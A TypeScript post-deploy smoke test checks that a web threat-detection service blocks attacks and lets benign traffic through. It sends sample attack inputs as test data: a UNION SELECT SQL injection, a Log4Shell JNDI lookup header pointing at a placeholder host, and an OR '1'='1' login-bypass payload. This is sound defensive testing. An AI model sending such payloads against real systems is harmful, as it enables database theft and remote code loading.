// Live post-deploy threat-detection smoke test.
//   npx tsx scripts/smoke.ts https://robodeebo.vercel.app
// Verifies health, security headers, edge blocking, body inspection, benign
// pass-through and the live security-state feed against a running deployment.
const base = (process.argv[2] || process.env.SMOKE_BASE_URL || "http://127.0.0.1:4097").replace(/\/$/, "");
const bypass = process.env.VERCEL_AUTOMATION_BYPASS_SECRET;
const headers: Record<string, string> = bypass ? { "x-vercel-protection-bypass": bypass } : {};

type Result = { name: string; ok: boolean; detail: string };
const results: Result[] = [];
const check = async (name: string, fn: () => Promise<string>) => {
  try { results.push({ name, ok: true, detail: await fn() }); }
  catch (e) { results.push({ name, ok: false, detail: e instanceof Error ? e.message : String(e) }); }
};
const assert = (cond: unknown, msg: string) => { if (!cond) throw new Error(msg); };

(async () => {
  const probe = await fetch(`${base}/api/health`, { headers, redirect: "manual" });
  const location = probe.headers.get("location") ?? "";
  const protectedDeploy = probe.status === 401 || ((probe.status === 302 || probe.status === 307) && /vercel\.com\/(sso|login)|_vercel_sso/.test(location)) || !(probe.headers.get("content-type") ?? "").includes("json");
  if (protectedDeploy) {
    const msg = `Deployment is behind Vercel Deployment Protection (HTTP ${probe.status}). Add the VERCEL_AUTOMATION_BYPASS_SECRET repo secret to run live checks on previews.`;
    console.log(process.env.GITHUB_ACTIONS ? `::notice title=Smoke test skipped::${msg}` : msg);
    process.exit(bypass ? 1 : 0); // with a bypass secret, protection here means misconfiguration
  }

  await check("health", async () => {
    const d = await probe.json();
    assert(d.ok, "health not ok");
    return `engine=${d.engine} backend=${d.backend}`;
  });
  await check("security headers", async () => {
    const r = await fetch(`${base}/dashboard`, { headers });
    for (const h of ["content-security-policy", "strict-transport-security", "x-frame-options", "x-content-type-options"]) assert(r.headers.get(h), `missing ${h}`);
    return "CSP, HSTS, XFO, nosniff present";
  });
  await check("edge blocks SQLi in query", async () => {
    const r = await fetch(`${base}/api/status?id=1%20UNION%20SELECT%20password%20FROM%20users`, { headers });
    assert(r.status === 403, `expected 403, got ${r.status}`);
    return "403";
  });
  await check("edge blocks Log4Shell header", async () => {
    const r = await fetch(`${base}/`, { headers: { ...headers, "user-agent": "${jndi:ldap://smoke.invalid/a}" } });
    assert(r.status === 403, `expected 403, got ${r.status}`);
    return "403";
  });
  await check("body inspection flags attack", async () => {
    const r = await fetch(`${base}/api/inspect`, { method: "POST", headers: { ...headers, "content-type": "application/json" }, body: JSON.stringify({ path: "/smoke/login", body: { user: "admin' OR '1'='1' --" } }) });
    const d = await r.json();
    assert(d.verdict === "block" || d.verdict === "flag", `verdict ${d.verdict}`);
    return `${d.verdict} score=${d.score}`;
  });
  await check("benign payload allowed", async () => {
    const r = await fetch(`${base}/api/inspect`, { method: "POST", headers: { ...headers, "content-type": "application/json" }, body: JSON.stringify({ path: "/smoke/contact", body: { message: "Hi, what are your hours?" } }) });
    const d = await r.json();
    assert(d.verdict === "allow", `verdict ${d.verdict}`);
    return "allow";
  });
  await check("live security state", async () => {
    const d = await (await fetch(`${base}/api/security/state`, { headers })).json();
    assert(typeof d.posture === "string" && d.totals.inspected >= 1, "state missing inspections");
    return `posture=${d.posture} inspected=${d.totals.inspected} backend=${d.backend}`;
  });

  for (const r of results) console.log(`${r.ok ? "PASS" : "FAIL"}  ${r.name} - ${r.detail}`);
  const failed = results.filter((r) => !r.ok).length;
  console.log(failed ? `\n${failed} smoke check(s) FAILED against ${base}` : `\nAll smoke checks passed against ${base}`);
  process.exit(failed ? 1 : 0);
})();
